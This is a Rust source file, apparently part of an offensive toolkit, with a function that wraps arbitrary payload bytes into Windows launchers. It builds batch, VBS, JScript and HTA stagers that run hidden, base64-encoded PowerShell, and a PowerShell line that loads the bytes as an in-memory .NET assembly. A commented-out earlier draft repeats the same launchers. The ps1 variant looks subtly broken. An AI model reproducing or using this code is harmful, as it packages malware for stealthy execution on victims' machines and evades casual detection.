// use pyo3::prelude::*;
// use base64::{Engine as _, engine::general_purpose};

// pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
//     let base64 = general_purpose::STANDARD.encode(&data);
    
//     match format {
//         "bat" => Ok(format!("powershell -nop -w hidden -enc {}", base64)),
//         "vbs" => Ok(format!("Dim x:x=WScript.CreateObject(\"WScript.Shell\"):x.run \"powershell -nop -w hidden -enc {}\"", base64)),
//         "ps1" => Ok(format!("[byte[]]$p=0x{};...", base64)), // Simplified
//         "js" => Ok(format!("var a=new ActiveXObject(\"WScript.Shell\"):a.Run(\"powershell -nop -w hidden -enc {}\",0,true)", base64)),
//         "hta" => Ok(format!("<html><script>var p=new ActiveXObject(\"WScript.Shell\");p.Run(\"powershell -nop -w hidden -enc {}\");WScript.Quit();</script></html>", base64)),
//         _ => Ok("Unknown".to_string())
//     }
// }


use pyo3::prelude::*;
use base64::{Engine as _, engine::general_purpose};

pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
    let base64 = general_purpose::STANDARD.encode(&data);
    
    match format {
        "bat" => Ok(format!(
            "@echo off\npowershell -nop -w hidden -enc {}\n\n", 
            base64
        )),
        
        "vbs" => Ok(format!(
            "Set x=CreateObject(\"WScript.Shell\")\nx.Run \"powershell -nop -w hidden -enc {}\",0,true\n", 
            base64
        )),
        
        "ps1" => Ok(format!(
            "[byte[]]$p=0x{};[Reflection.Assembly]::Load($p)\n",
            data.iter().map(|b| format!("{:02x}", b)).collect::<String>()
        )),
        
        "js" => Ok(format!(
            "var x=new ActiveXObject(\"WScript.Shell\");\nx.Run(\"powershell -nop -w hidden -enc {}\",0,true)\n", 
            base64
        )),
        
        "hta" => Ok(format!(
            "<HTA:APPLICATION><body><script>var w=new ActiveXObject(\"WScript.Shell\");w.Run('powershell -nop -w hidden -enc {}')</script></body></HTA:APPLICATION>",
            base64
        )),
        
        _ => Ok("Unknown".to_string())
    }
}
